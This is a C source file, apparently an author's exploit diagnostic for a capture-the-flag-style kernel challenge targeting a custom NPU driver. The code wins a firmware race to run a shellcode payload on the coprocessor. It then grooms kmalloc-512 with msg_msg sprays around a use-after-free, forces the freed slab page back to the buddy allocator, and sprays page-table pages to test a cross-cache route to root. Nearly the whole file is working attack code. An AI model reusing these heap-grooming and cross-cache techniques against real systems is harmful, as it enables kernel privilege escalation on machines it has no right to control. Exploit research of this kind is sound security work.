/*
 * xcache.c - AUTHOR DIAGNOSTIC (not shipped). Feasibility probe: can a freed
 * kmalloc-512 slab page (the UAF request block's bucket) be recycled by the
 * buddy allocator into a last-level page table (PTE page) - i.e. is a
 * cross-cache -> page-tables attack a viable single-primitive root on this
 * build?
 *
 * Method, giving the attack every advantage:
 *   1. Bug 1: bring the coprocessor payload online (same as the real solve).
 *   2. Groom kmalloc-512: spray msg_msg (464B -> kmalloc-512) in a PRE wave,
 *      open the victim hole (request block kzalloc) bracketed by a POST wave,
 *      so the victim slab is densely co-resident with objects we own.
 *   3. Free every msg_msg we own: the victim object is already free (session
 *      closed), so any slab that held only our objects + the victim now goes
 *      fully empty. Over-free thousands so surplus empty slabs overflow the
 *      SLUB partial lists and are returned to the buddy allocator.
 *   4. Spray PTE pages: many 2MB anon mappings, faulting one page at every
 *      64-entry boundary so that, wherever the victim's 512B object sits in a
 *      4KB page, its first word aliases a *present* user PTE.
 *   5. Detect passively: the dangling msgid slots still address the 64 words of
 *      the freed object. If its page became a PTE page, peek() reads present
 *      user PTEs (NX set, plausible PFN). That is cross-cache crossover = root.
 *
 * Verdict per boot: XCACHE: LANDED (crossed into a page table) or
 * XCACHE: NO-CROSS (freed page was never recycled as a PTE page).
 */
#define _GNU_SOURCE
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <fcntl.h>
#include <unistd.h>
#include <errno.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/stat.h>
#include <sys/wait.h>
#include <sys/prctl.h>
#include <signal.h>
#include <sys/ipc.h>
#include <sys/msg.h>

#include "mbox.h"
#include "nim.h"
#include "npu_uapi.h"
#include "payload_abi.h"
#include "payload_blob.h"

#define DA(off) (g_data + ((off) - MBOX_DATA_OFF))

static unsigned char *g_data;
static volatile struct xctl *g_x;
static int g_fd;

static void die(const char *m) { dprintf(2, "xcache: %s (errno=%d)\n", m, errno); _exit(1); }
static void log_(const char *m) { dprintf(1, "[*] %s\n", m); }

static void wait_ack(uint32_t want)
{
	for (int i = 0; i < 100000; i++) { if (g_x->ack >= want) return; usleep(200); }
	die("timeout waiting for payload ack");
}

/* ------------------------------ Bug 1 ------------------------------------- */
#define RACE_NODES  0x20000u
#define RACE_NOFF   0x100000u
#define RACE_TRIES  2000
#define SLOT_GOOD   0u
#define SLOT_BAD    (FW_MAX_OBJECTS + MSG_PING)

static pid_t spawn_flipper(void)
{
	volatile struct nim_node *n = (volatile struct nim_node *)(g_data + RACE_NOFF);
	pid_t p = fork();
	if (p < 0) die("fork");
	if (p > 0) return p;
	prctl(PR_SET_PDEATHSIG, SIGKILL);
	for (;;)
		for (uint32_t i = 0; i < RACE_NODES; i++) { n[i].slot = SLOT_BAD; n[i].slot = SLOT_GOOD; }
}

static void pwn_coproc(struct npu_submit *sub)
{
	struct nim_header *h = (struct nim_header *)g_data;
	struct nim_node *n = (struct nim_node *)(g_data + RACE_NOFF);
	pid_t flip; int att;

	memcpy(g_data + FW_SHELLCODE_OFF, payload_blob, sizeof(payload_blob));
	memset((void *)g_x, 0, sizeof(*g_x));
	memset(g_data, 0, sizeof(*h));
	h->magic = NIM_MAGIC; h->version = NIM_VERSION;
	h->node_off = RACE_NOFF; h->node_count = RACE_NODES;
	for (uint32_t i = 0; i < RACE_NODES; i++) { n[i].slot = SLOT_GOOD; n[i].flags = 0; n[i].value = FW_SHELLCODE_ADDR; }
	memset(sub, 0, sizeof(*sub));
	sub->model_len = RACE_NOFF + RACE_NODES * sizeof(*n);

	flip = spawn_flipper();
	for (att = 1; att <= RACE_TRIES; att++) {
		if (ioctl(g_fd, NPU_SUBMIT, sub) && errno != ETIMEDOUT) die("SUBMIT");
		ioctl(g_fd, NPU_PING, 0);
		if (g_x->status == XS_READY) break;
	}
	kill(flip, SIGKILL); waitpid(flip, NULL, 0);
	if (g_x->status != XS_READY) die("lost the Bug 1 race");
	dprintf(1, "[*] race won after %d LOAD(s)\n", att);
}

/* ------------------------- Bug 2 hole primitive --------------------------- */
struct hole { uint32_t base; uint32_t tickets[NPU_MAX_ARM]; uint32_t n; };

static void make_hole(struct hole *h, uint32_t count)
{
	struct npu_run arm = { .count = count, .tickets = (uint64_t)(uintptr_t)h->tickets };
	int vic = open(NPU_DEV_NODE, O_RDWR);
	if (vic < 0) die("open victim");
	h->base = g_x->nheld; h->n = count;
	if (ioctl(vic, NPU_RUN, &arm)) die("ARM");
	for (int i = 0; i < 100000 && g_x->nheld < h->base + count; i++) usleep(100);
	if (g_x->nheld < h->base + count) die("payload did not withhold frames");
	close(vic);
}

static uint64_t peek(const struct hole *h, uint32_t f)
{
	struct npu_result gr;
	memset(&gr, 0, sizeof(gr)); gr.ticket = h->tickets[f];
	if (ioctl(g_fd, NPU_GET_RESULT, &gr)) return 0;
	return gr.scalar;
}

/* --------------------------- kmalloc-512 spray ---------------------------- */
struct msgbuf512 { long mtype; char mtext[MM_TEXT]; };

#define MAX_Q 2048
static int g_q[MAX_Q];
static int g_nq;

/* send `n` msg_msg (464B -> kmalloc-512) across fresh queues; remember qids */
static int spray_512(int n)
{
	struct msgbuf512 mb; int sent = 0;
	mb.mtype = 0x5151; memset(mb.mtext, 0x41, MM_TEXT);
	while (sent < n && g_nq < MAX_Q) {
		int q = msgget(IPC_PRIVATE, 0600 | IPC_CREAT);
		if (q < 0) break;
		g_q[g_nq++] = q;
		for (int i = 0; i < 24 && sent < n; i++, sent++)
			if (msgsnd(q, &mb, MM_TEXT, IPC_NOWAIT)) break;
	}
	return sent;
}

static void free_all_512(void)
{
	for (int i = 0; i < g_nq; i++) msgctl(g_q[i], IPC_RMID, NULL);
	g_nq = 0;
}

/* confirm the primitive is live this boot: reclaim one hole with a msg_msg */
static int baseline_reclaim_ok(void)
{
	struct hole h; struct msgbuf512 mb;
	int q = msgget(IPC_PRIVATE, 0600 | IPC_CREAT);
	int ok;
	if (q < 0) return 0;
	mb.mtype = 0x1122; memset(mb.mtext, 0x42, MM_TEXT);
	make_hole(&h, NPU_MAX_ARM);
	if (msgsnd(q, &mb, MM_TEXT, 0)) { msgctl(q, IPC_RMID, NULL); return 0; }
	ok = (peek(&h, MM_FRAME_TS) == MM_TEXT);
	msgctl(q, IPC_RMID, NULL);
	return ok;
}

/* --------------------------- PTE page spray ------------------------------- */
/*
 * Each 2MB region gets its own last-level PTE page. Fault one 4KB page at every
 * 64-entry (256KB) boundary so entries {0,64,...,448} are present; whatever
 * 512B slot the victim occupies in a recycled 4KB page, its first word then
 * aliases a present user PTE. ~8 faults/region keeps RAM tiny and fast.
 */
#define PT_REGIONS 768
#define PT_SPAN    (2u * 1024 * 1024)
static void spray_ptes(void)
{
	for (int r = 0; r < PT_REGIONS; r++) {
		volatile unsigned char *p = mmap(NULL, PT_SPAN, PROT_READ | PROT_WRITE,
						 MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
		if (p == MAP_FAILED) return;
		for (int k = 0; k < 8; k++)
			p[(size_t)k * 64 * 4096] = 0x5a;   /* populate entry k*64 */
		/* intentionally not unmapped: keep the PTE pages alive for the scan */
	}
}

/* is `w` a present, user, NX PTE pointing at a plausible guest frame? */
static int pte_like(uint64_t w)
{
	uint64_t pfn = (w >> 12) & 0xffffffffffULL;
	if ((w & 0x7) != 0x7) return 0;        /* present | rw | user */
	if (!((w >> 63) & 1)) return 0;        /* NX (data page)      */
	if (pfn == 0 || pfn > 0x200000) return 0;  /* < 8GB of frames */
	return 1;
}

int main(void)
{
	struct npu_submit sub;
	struct hole vic;
	int hits = 0;

	g_fd = open(NPU_DEV_NODE, O_RDWR);
	if (g_fd < 0) die("open /dev/npu");
	g_data = mmap(NULL, MBOX_DATA_SIZE, PROT_READ | PROT_WRITE, MAP_SHARED, g_fd, 0);
	if (g_data == MAP_FAILED) die("mmap");
	g_x = (volatile struct xctl *)DA(XCTL_OFF);

	pwn_coproc(&sub);
	log_("coprocessor compromised (payload online)");

	if (!baseline_reclaim_ok()) { dprintf(1, "XCACHE: PRIMITIVE-FAIL\n"); return 0; }
	log_("UAF primitive confirmed (msg_msg reclaims the block)");

	/* 2. groom: PRE wave, victim bracketed, POST wave */
	spray_512(4000);
	make_hole(&vic, NPU_MAX_ARM);       /* request block freed; 64 slots dangle */
	spray_512(4000);
	log_("victim hole opened, bracketed by kmalloc-512 spray");

	/* 3. free everything we own -> empty the victim's slab; over-free so the
	 * surplus empties overflow the partial lists and fall back to buddy */
	free_all_512();
	log_("freed the kmalloc-512 spray (victim slab should go empty -> buddy)");
	/* a little extra churn/pressure to encourage empty-slab reclaim to buddy */
	for (int i = 0; i < 6; i++) { spray_512(2000); free_all_512(); }

	/* 4. grab the freed order-0 pages as PTE pages */
	spray_ptes();
	log_("sprayed PTE pages over the freed slab pages");

	/* 5. does the freed object now read back as page-table entries? */
	for (uint32_t f = 0; f < NPU_MAX_ARM; f++) {
		uint64_t w = peek(&vic, f);
		if (pte_like(w)) {
			dprintf(1, "[*] victim word %u = %#llx  (present user PTE, pfn %#llx)\n",
				f, (unsigned long long)w, (unsigned long long)((w >> 12) & 0xffffffffffULL));
			hits++;
		}
	}

	if (hits) dprintf(1, "XCACHE: LANDED (%d PTE word(s) in the freed block)\n", hits);
	else      dprintf(1, "XCACHE: NO-CROSS (freed slab page not recycled as a page table)\n");
	return 0;
}
